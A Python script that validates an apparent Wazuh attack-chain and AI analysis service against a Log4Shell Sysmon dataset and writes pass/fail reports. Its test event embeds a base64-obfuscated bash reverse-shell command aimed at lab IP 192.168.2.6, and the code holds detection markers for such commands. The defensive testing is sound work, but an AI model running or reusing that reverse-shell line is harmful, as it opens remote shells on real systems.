#!/opt/ai-analysis-service/.venv/bin/python
import argparse
import json
import subprocess
import sys
import zipfile
from dataclasses import dataclass, asdict
from pathlib import Path
from typing import Any, Dict, List, Optional
from xml.etree import ElementTree as ET

sys.path.insert(0, "/opt/ai-analysis-service")

import wazuh_attack_chain_analyzer as analyzer


DEFAULT_DATASET = (
    "/opt/Security-Datasets/datasets/compound/Log4Shell/"
    "syslog_sysmon_log4shell_cve2021_44228_jndi_reference.zip"
)
DEFAULT_REPORT_JSON = "/home/ubuntu/log4shell_validation_report.json"
DEFAULT_REPORT_MD = "/home/ubuntu/log4shell_validation_report.md"


@dataclass
class ValidationVerdict:
    name: str
    passed: bool
    detail: str


def _coalesce(*values: Any, default: str = "unknown") -> str:
    for value in values:
        if value not in (None, "", "-"):
            return str(value)
    return default


def _load_dataset_lines(dataset_zip: Path) -> List[str]:
    with zipfile.ZipFile(dataset_zip) as archive:
        member = archive.namelist()[0]
        return archive.read(member).decode("utf-8", "ignore").splitlines()


def _normalize_record(raw_line: str) -> Optional[Dict[str, Any]]:
    record = json.loads(raw_line)
    xml_text = record.get("SyslogMessage", "")
    if "<Event>" not in xml_text:
        return None

    try:
        xml = ET.fromstring(xml_text)
    except ET.ParseError:
        return None

    event_id = xml.findtext("./System/EventID") or "0"
    event_data = {
        node.attrib.get("Name", ""): node.text or ""
        for node in xml.findall("./EventData/Data")
    }

    timestamp = record.get("TimeGenerated") or record.get("EventTime")
    command = _coalesce(event_data.get("CommandLine"))
    process = _coalesce(event_data.get("Image"))
    file_path = _coalesce(event_data.get("TargetFilename"))
    user = _coalesce(event_data.get("User"))
    src_ip = _coalesce(event_data.get("SourceIp"))
    dst_ip = _coalesce(event_data.get("DestinationIp"))

    event_action = {
        "1": "process create",
        "3": "network connect",
        "5": "process terminate",
        "11": "file create",
        "23": "file delete",
    }.get(event_id, "unknown")
    description = {
        "1": "Linux Sysmon process create",
        "3": "Linux Sysmon network connection",
        "5": "Linux Sysmon process terminate",
        "11": "Linux Sysmon file create",
        "23": "Linux Sysmon file delete",
    }.get(event_id, f"Linux Sysmon event {event_id}")

    groups = ["linux", "sysmon"]
    if event_id == "1":
        groups += ["process_create", "execution"]
    if event_id == "3":
        groups += ["network"]
    if event_id == "11":
        groups += ["file_create"]

    evidence_blob = " ".join(
        [
            command.lower() if command != "unknown" else "",
            process.lower() if process != "unknown" else "",
            file_path.lower() if file_path != "unknown" else "",
            dst_ip.lower() if dst_ip != "unknown" else "",
        ]
    )
    level = 4
    if any(marker in evidence_blob for marker in ["bash -c", "bash -i", "base64 -d"]):
        level = 12
    elif event_id == "3" and dst_ip == "192.168.2.6":
        level = 10
    elif event_id in {"1", "11"}:
        level = 7

    row = {
        "timestamp": analyzer.to_naive_dt(timestamp),
        "agent_id": "log4shell-demo",
        "agent_name": record.get("Computer") or record.get("HostName") or "unknown",
        "src_ip": src_ip,
        "dst_ip": dst_ip,
        "user": user,
        "command": command,
        "process": process,
        "file_path": file_path,
        "event_action": event_action,
        "rule_level": level,
        "rule_description": description,
        "rule_id": f"linux-sysmon-{event_id}",
        "rule_groups": groups,
        "decoder": "linux-sysmon",
        "location": "syslog",
    }
    prepared = analyzer.prepare_event_record(row)
    prepared["event_id"] = event_id
    return prepared


def _select_attack_slice(records: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
    selected = []
    for record in records:
        command = str(record.get("command") or "").lower()
        process = str(record.get("process") or "").lower()
        dst_ip = str(record.get("dst_ip") or "")
        if any(marker in command for marker in ["bash -c", "bash -i", "base64 -d"]):
            selected.append(record)
            continue
        if "java" in process or "bash" in process or "base64" in process:
            selected.append(record)
            continue
        if dst_ip == "192.168.2.6":
            selected.append(record)
    selected.sort(key=lambda item: item["timestamp"])
    return selected


def _to_timeline(records: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
    timeline = []
    for record in records:
        timeline.append(
            {
                "timestamp": record["timestamp"].isoformat(),
                "agent_id": record["agent_id"],
                "agent_name": record["agent_name"],
                "src_ip": record["src_ip"],
                "dst_ip": record["dst_ip"],
                "user": record["user"],
                "command": record["command"],
                "process": record["process"],
                "file_path": record["file_path"],
                "event_action": record["event_action"],
                "rule_id": record["rule_id"],
                "rule_level": int(record["rule_level"]),
                "rule_description": record["rule_description"],
                "decoder": record["decoder"],
                "location": record["location"],
                "attack_stage": record["attack_stage"],
                "stage_confidence": record["stage_confidence"],
                "stage_reason": record["stage_reason"],
                "attack_stage_candidates": record["attack_stage_candidates"],
                "stage_score_map": record["stage_score_map"],
                "stage_reasons": record["stage_reasons"],
                "mitre_tactics": record["mitre_tactics"],
                "mitre_techniques": record["mitre_techniques"],
                "mitre_technique_ids": record["mitre_technique_ids"],
                "mitre_reason": record["mitre_reason"],
            }
        )
    return timeline


def _extract_observations(records: List[Dict[str, Any]]) -> Dict[str, Any]:
    commands = [
        str(record.get("command") or "")
        for record in records
        if record.get("command") not in (None, "", "unknown")
    ]
    dst_ips = sorted(
        {
            str(record.get("dst_ip"))
            for record in records
            if record.get("dst_ip") not in (None, "", "unknown")
        }
    )
    processes = sorted(
        {
            str(record.get("process"))
            for record in records
            if record.get("process") not in (None, "", "unknown")
        }
    )
    files = sorted(
        {
            str(record.get("file_path"))
            for record in records
            if record.get("file_path") not in (None, "", "unknown")
        }
    )
    return {
        "command_samples": commands[:8],
        "destination_ips": dst_ips,
        "processes": processes,
        "files": files,
    }


def _run_ai_probe() -> Dict[str, Any]:
    payload = {
        "generated_at": "2026-04-18T00:00:00Z",
        "events": [
            {
                "timestamp": "2022-05-11T18:10:22Z",
                "agent": {"id": "log4shell-demo", "name": "UBUNTU5"},
                "manager": {"name": "validator"},
                "id": "sample-1",
                "full_log": "bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjIuNi80NDMgMD4mMQo=}|{base64,-d}|{bash,-i}",
                "location": "syslog",
                "decoder": {"name": "linux-sysmon"},
                "data": {
                    "command": "bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjIuNi80NDMgMD4mMQo=}|{base64,-d}|{bash,-i}",
                    "process": "/bin/bash",
                    "src_ip": "192.168.2.5",
                    "dst_ip": "192.168.2.6",
                    "user": "tomcat",
                },
            }
        ],
        "assets": {"dataset": "log4shell-demo"},
    }
    command = [
        "curl",
        "-sS",
        "-X",
        "POST",
        "http://127.0.0.1:8088/ai/analyze",
        "-H",
        "content-type: application/json",
        "-d",
        json.dumps(payload, ensure_ascii=False),
    ]
    completed = subprocess.run(
        command,
        capture_output=True,
        text=True,
        check=False,
        timeout=120,
    )
    result = {
        "returncode": completed.returncode,
        "stdout": (completed.stdout or "").strip(),
        "stderr": (completed.stderr or "").strip(),
    }
    if completed.returncode == 0:
        try:
            result["parsed"] = json.loads(completed.stdout)
        except json.JSONDecodeError:
            result["parsed"] = None
    return result


def _build_verdicts(
    records: List[Dict[str, Any]],
    stage_summary: Dict[str, Any],
    mitre_summary: Dict[str, Any],
    response_plan: Dict[str, Any],
    ai_probe: Dict[str, Any],
) -> List[ValidationVerdict]:
    commands = " ".join(str(record.get("command") or "") for record in records).lower()
    verdicts = [
        ValidationVerdict(
            "specific_commands_detected",
            any(marker in commands for marker in ["bash -c", "bash -i", "base64 -d"]),
            "样本中应存在反连 shell 相关命令行",
        ),
        ValidationVerdict(
            "chain_contains_execution",
            "Execution" in set(stage_summary.get("path") or []),
            f"当前阶段路径: {stage_summary.get('path') or []}",
        ),
        ValidationVerdict(
            "mitre_maps_command_execution",
            any(
                tech_id in {"T1059", "T1059.004"}
                for tech_id in (mitre_summary.get("technique_ids") or [])
            ),
            f"当前 MITRE 技术: {mitre_summary.get('technique_ids') or []}",
        ),
        ValidationVerdict(
            "response_contains_containment",
            bool(
                {"block_ip", "isolate_host", "kill_process"}
                & set(response_plan.get("automated_actions") or [])
            ),
            f"当前自动化动作: {response_plan.get('automated_actions') or []}",
        ),
    ]

    ai_parsed = ai_probe.get("parsed")
    if ai_parsed:
        classification = str(ai_parsed.get("classification") or "")
        verdicts.append(
            ValidationVerdict(
                "ai_flags_high_risk_command_execution",
                classification in {"command_execution", "reverse_shell", "malware"},
                f"AI classification={classification}",
            )
        )
    else:
        verdicts.append(
            ValidationVerdict(
                "ai_flags_high_risk_command_execution",
                False,
                (
                    "AI probe unavailable: "
                    + (ai_probe.get("stdout") or ai_probe.get("stderr") or "no response")
                ),
            )
        )
    return verdicts


def _render_markdown(report: Dict[str, Any]) -> str:
    lines = [
        "# Log4Shell Validation Report",
        "",
        f"- Dataset: `{report['dataset']}`",
        f"- Total parsed records: `{report['record_counts']['total']}`",
        f"- Attack-slice records: `{report['record_counts']['attack_slice']}`",
        "",
        "**Observations**",
        "",
        f"- Destination IPs: `{', '.join(report['observations']['destination_ips']) or 'none'}`",
        f"- Processes: `{', '.join(report['observations']['processes'][:8]) or 'none'}`",
        f"- Files: `{', '.join(report['observations']['files'][:8]) or 'none'}`",
        "",
        "Command samples:",
    ]
    for command in report["observations"]["command_samples"]:
        lines.append(f"- `{command}`")
    lines.extend(
        [
            "",
            "**Stage Summary**",
            "",
            f"- Path: `{report['stage_summary'].get('path')}`",
            f"- Current stage: `{report['stage_summary'].get('current_stage')}`",
            f"- Confidence: `{report['stage_summary'].get('confidence')}`",
            "",
            "**MITRE Summary**",
            "",
            f"- Techniques: `{report['mitre_summary'].get('technique_ids')}`",
            f"- Coverage: `{report['mitre_summary'].get('coverage')}`",
            "",
            "**Response Plan**",
            "",
            f"- Playbook: `{report['response_plan'].get('playbook')}`",
            f"- Urgency: `{report['response_plan'].get('urgency')}`",
            f"- Automated actions: `{report['response_plan'].get('automated_actions')}`",
            f"- Forensics actions: `{report['response_plan'].get('forensics_actions')}`",
            "",
            "**Verdicts**",
            "",
        ]
    )
    for verdict in report["verdicts"]:
        status = "PASS" if verdict["passed"] else "FAIL"
        lines.append(f"- `{status}` {verdict['name']}: {verdict['detail']}")
    lines.extend(
        [
            "",
            "**AI Probe**",
            "",
            "```json",
            json.dumps(report["ai_probe"], ensure_ascii=False, indent=2),
            "```",
            "",
        ]
    )
    return "\n".join(lines)


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--dataset", default=DEFAULT_DATASET)
    parser.add_argument("--report-json", default=DEFAULT_REPORT_JSON)
    parser.add_argument("--report-md", default=DEFAULT_REPORT_MD)
    args = parser.parse_args()

    dataset = Path(args.dataset)
    lines = _load_dataset_lines(dataset)
    records = [record for record in (_normalize_record(line) for line in lines) if record]
    attack_slice = _select_attack_slice(records)
    timeline = _to_timeline(attack_slice)

    stage_summary = analyzer.build_stage_summary(timeline)
    mitre_summary = analyzer.build_chain_mitre_summary(timeline)
    response_plan = analyzer.build_chain_response_plan(
        stage_summary=stage_summary,
        severity="critical",
        risk_score=95,
        lateral_movement=False,
        involved_agents=[attack_slice[0]["agent_name"]] if attack_slice else [],
        attacker_ips=[record["src_ip"] for record in attack_slice if record["src_ip"] != "unknown"],
        dst_ips=[record["dst_ip"] for record in attack_slice if record["dst_ip"] != "unknown"],
        files=[record["file_path"] for record in attack_slice if record["file_path"] != "unknown"],
        processes=[record["process"] for record in attack_slice if record["process"] != "unknown"],
        affected_users=[record["user"] for record in attack_slice if record["user"] != "unknown"],
    )
    ai_probe = _run_ai_probe()
    verdicts = _build_verdicts(
        attack_slice,
        stage_summary,
        mitre_summary,
        response_plan,
        ai_probe,
    )

    report = {
        "dataset": str(dataset),
        "record_counts": {
            "total": len(records),
            "attack_slice": len(attack_slice),
        },
        "observations": _extract_observations(attack_slice),
        "stage_summary": stage_summary,
        "mitre_summary": mitre_summary,
        "response_plan": response_plan,
        "ai_probe": ai_probe,
        "verdicts": [asdict(verdict) for verdict in verdicts],
    }

    Path(args.report_json).write_text(
        json.dumps(report, ensure_ascii=False, indent=2),
        encoding="utf-8",
    )
    Path(args.report_md).write_text(
        _render_markdown(report),
        encoding="utf-8",
    )

    print(json.dumps(report, ensure_ascii=False, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
